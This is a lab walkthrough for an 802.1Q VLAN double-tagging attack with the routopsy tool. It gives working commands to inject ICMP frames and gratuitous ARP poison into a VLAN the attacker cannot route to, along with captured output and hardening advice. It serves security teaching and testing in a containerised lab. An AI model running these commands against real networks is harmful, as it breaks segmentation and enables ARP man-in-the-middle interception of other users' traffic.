# VLAN double-tag hopping walkthrough

An 802.1Q **double-tagging** attack with `routopsy --vlan-hop`: send a frame into
a VLAN you are not a member of, by exploiting how a trunk handles its **native
VLAN**.

## Topology

```
  attacker 10.0.1.66  --[VLAN 1]--  sw1 ==trunk(native 1, tagged 20)== sw2  --[VLAN 20]--  victim 10.0.20.10
```

`sw1` and `sw2` are VLAN-filtering Linux bridges joined by an 802.1Q trunk whose
**native VLAN is 1**. The attacker is on VLAN 1; the victim is on VLAN 20. Normal
L2/L3 segmentation means the attacker cannot reach the victim.

## Why double-tagging works

A trunk carries its native VLAN **untagged**. So when `sw1` forwards a native-VLAN
frame onto the trunk, it **pops one tag**. The attacker sends a frame with *two*
tags:

```
[ Ether ][ 802.1Q vlan=1 (native) ][ 802.1Q vlan=20 (target) ][ IP/ARP … ]
```

`sw1` accepts it on the native VLAN (outer tag 1), and on egress to the trunk pops
that outer tag — putting a **VLAN-20-tagged** frame on the wire. `sw2` receives a
normal VLAN-20 frame and delivers it to the victim. The attacker has reached
VLAN 20.

It is **one-way**: only the first hop pops a tag, and the victim has no tagged
path back, so this *injects* into the far VLAN rather than opening a session.

## Run it

```bash
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh

# Watch the victim (VLAN 20) in one shell:
sudo docker exec clab-routopsyvlan-victim tcpdump -ni eth1 -e icmp or arp

# Hop an ICMP echo from VLAN 1 into VLAN 20:
sudo docker exec clab-routopsyvlan-attacker \
  routopsy --vlan-hop --interface eth1 --vlan-native 1 --vlan-target 20 \
           --vlan-target-ip 10.0.20.10 --vlan-src-ip 10.0.20.66 --vlan-count 6

./destroy.sh
```

## What proves it worked

The victim — in **VLAN 20** — logs the echo request sourced from `10.0.20.66`,
arriving from the attacker's MAC:

```
aa:c1:ab:5e:ac:c0 > ff:ff:ff:ff:ff:ff, ethertype IPv4, 10.0.20.66 > 10.0.20.10: ICMP echo request
```

The attacker is in VLAN 1 and has no route to `10.0.20.0/24`, yet the frame landed
in VLAN 20. Segmentation broken. (You'll also see the victim ARP for `10.0.20.66`
— that reply has nowhere to go, which is the one-way nature in action.)

## Injecting a cross-VLAN ARP poison

`--vlan-arp-mac` swaps the ICMP for a gratuitous ARP, delivered into the target
VLAN to poison a host's cache there:

```bash
ATK=$(sudo docker exec clab-routopsyvlan-attacker cat /sys/class/net/eth1/address)
sudo docker exec clab-routopsyvlan-attacker \
  routopsy --vlan-hop --interface eth1 --vlan-native 1 --vlan-target 20 \
           --vlan-src-ip 10.0.20.1 --vlan-arp-mac "$ATK" --vlan-count 5
```

The ARP frame reaches VLAN 20 the same way the ICMP did. Whether the victim
*caches* it is the usual Linux ARP nuance (see the ARP MITM lab): an unsolicited
reply won't **create** a missing entry (needs `arp_accept=1`) and the merge-update
only refreshes an **existing** one. Against a host that already has the spoofed IP
cached, the entry flips to the attacker's MAC — an ARP MITM reaching a VLAN the
attacker cannot route to.

## Preconditions (why a real network may resist this)

- The attacker must be on the trunk's **native VLAN**. Best practice is to set the
  native VLAN to an unused, black-holed ID (and/or `vlan dot1q tag native`), which
  defeats the attack — nothing to pop into.
- The inner VLAN must actually be **trunked** to the far switch.
- The outer tag must match the native VLAN exactly.

## Hardening

- Set the trunk **native VLAN to an unused VLAN** and/or tag all native traffic
  (`vlan dot1q tag native`). Don't use VLAN 1 for anything.
- Put access ports in a dedicated VLAN, never the trunk native.
- Restrict trunks to the VLANs they must carry (prune VLAN 20 off trunks that
  don't need it).

> Only hop VLANs on networks you are authorised to test.
